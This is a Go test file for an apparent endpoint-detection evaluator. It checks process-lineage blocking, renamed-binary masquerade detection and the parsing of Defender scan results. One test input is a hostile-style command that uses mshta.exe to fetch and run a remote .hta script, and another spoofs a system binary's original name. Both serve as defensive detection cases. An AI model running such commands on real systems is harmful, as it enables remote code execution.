// STATUS: DIAMANT VGT SUPREME
package mhx

import (
	"testing"
	"time"
)

func TestBrowserLaunchingIDEOrRendererDoesNotTriggerLineageBlock(t *testing.T) {
	cases := []ProcessEvent{
		{
			Image:       "chrome.exe",
			ImagePath:   `C:\Program Files\Google\Chrome\Application\chrome.exe`,
			CommandLine: `"chrome.exe" --type=renderer`,
			Ancestry:    []ProcessIdentity{{Image: "chrome.exe"}},
		},
		{
			Image:       "VSCodium.exe",
			ImagePath:   `C:\Program Files\VSCodium\VSCodium.exe`,
			CommandLine: `"VSCodium.exe"`,
			Ancestry:    []ProcessIdentity{{Image: "chrome.exe"}},
		},
		{
			Image:       "Antigravity.exe",
			ImagePath:   `C:\Users\alice\AppData\Local\Programs\antigravity\Antigravity.exe`,
			CommandLine: `"Antigravity.exe" --type=gpu-process`,
			Ancestry:    []ProcessIdentity{{Image: "chrome.exe"}},
		},
	}
	for _, ev := range cases {
		res := (Evaluator{}).Analyze(ev)
		if res.Disposition == DispositionBlock {
			t.Fatalf("%s falsely blocked with signals %v", ev.Image, res.Signals)
		}
	}
}

func TestBrowserLaunchingLolbinStillBlocked(t *testing.T) {
	ev := ProcessEvent{
		Image:       "mshta.exe",
		ImagePath:   `C:\Windows\System32\mshta.exe`,
		CommandLine: `mshta.exe https://example.invalid/x.hta`,
		Ancestry:    []ProcessIdentity{{Image: "chrome.exe"}},
	}
	res := (Evaluator{}).Analyze(ev)
	if res.Disposition != DispositionBlock {
		t.Fatalf("browser -> mshta.exe escaped block: %+v", res)
	}
}

func TestMUISuffixNotReportedAsRenamedSystemBinary(t *testing.T) {
	ev := ProcessEvent{
		Image:             "svchost.exe",
		ImagePath:         `C:\Windows\System32\svchost.exe`,
		ParentImage:       "services.exe",
		ParentPath:        `C:\Windows\System32\services.exe`,
		OriginalImageName: "svchost.exe.mui",
		SignerStatus:      "Valid",
	}
	if breach, reason := CheckLineageBreachEvent(ev); breach {
		t.Fatalf("svchost.exe.mui falsely flagged as lineage breach: %s", reason)
	}
	if ok, reason := verifySystemAppEvent(ev); !ok {
		t.Fatalf("svchost.exe.mui falsely failed system app verify: %s", reason)
	}

	// Real masquerade must still fail closed.
	spoof := ev
	spoof.OriginalImageName = "cmd.exe.mui"
	if breach, _ := CheckLineageBreachEvent(spoof); !breach {
		t.Fatal("spoofed cmd.exe.mui as svchost.exe escaped lineage breach")
	}
}

func TestClassifyMpCmdRunOutcomeDoesNotFabricateThreatOnExit2(t *testing.T) {
	now := time.Now().UTC()
	res := classifyMpCmdRunOutcome(`C:\Temp\a.dll`, `MpCmdRun.exe`, now, 50, 2, "Scan finished.", false)
	if res.ThreatFound || res.Status != "INCONCLUSIVE" {
		t.Fatalf("exit 2 without threat name falsely confirmed threat: %+v", res)
	}

	realThreat := classifyMpCmdRunOutcome(`C:\Temp\eicar.com`, `MpCmdRun.exe`, now, 50, 2, "Threat : Virus:DOS/EICAR_Test_File", false)
	if !realThreat.ThreatFound || realThreat.Status != "THREAT_FOUND" || realThreat.ThreatName != "Virus:DOS/EICAR_Test_File" {
		t.Fatalf("real threat line failed to parse: %+v", realThreat)
	}

	clean := classifyMpCmdRunOutcome(`C:\Temp\ok.dll`, `MpCmdRun.exe`, now, 20, 0, "found no threats", false)
	if clean.ThreatFound || clean.Status != "CLEAN" {
		t.Fatalf("exit 0 not classified clean: %+v", clean)
	}
}
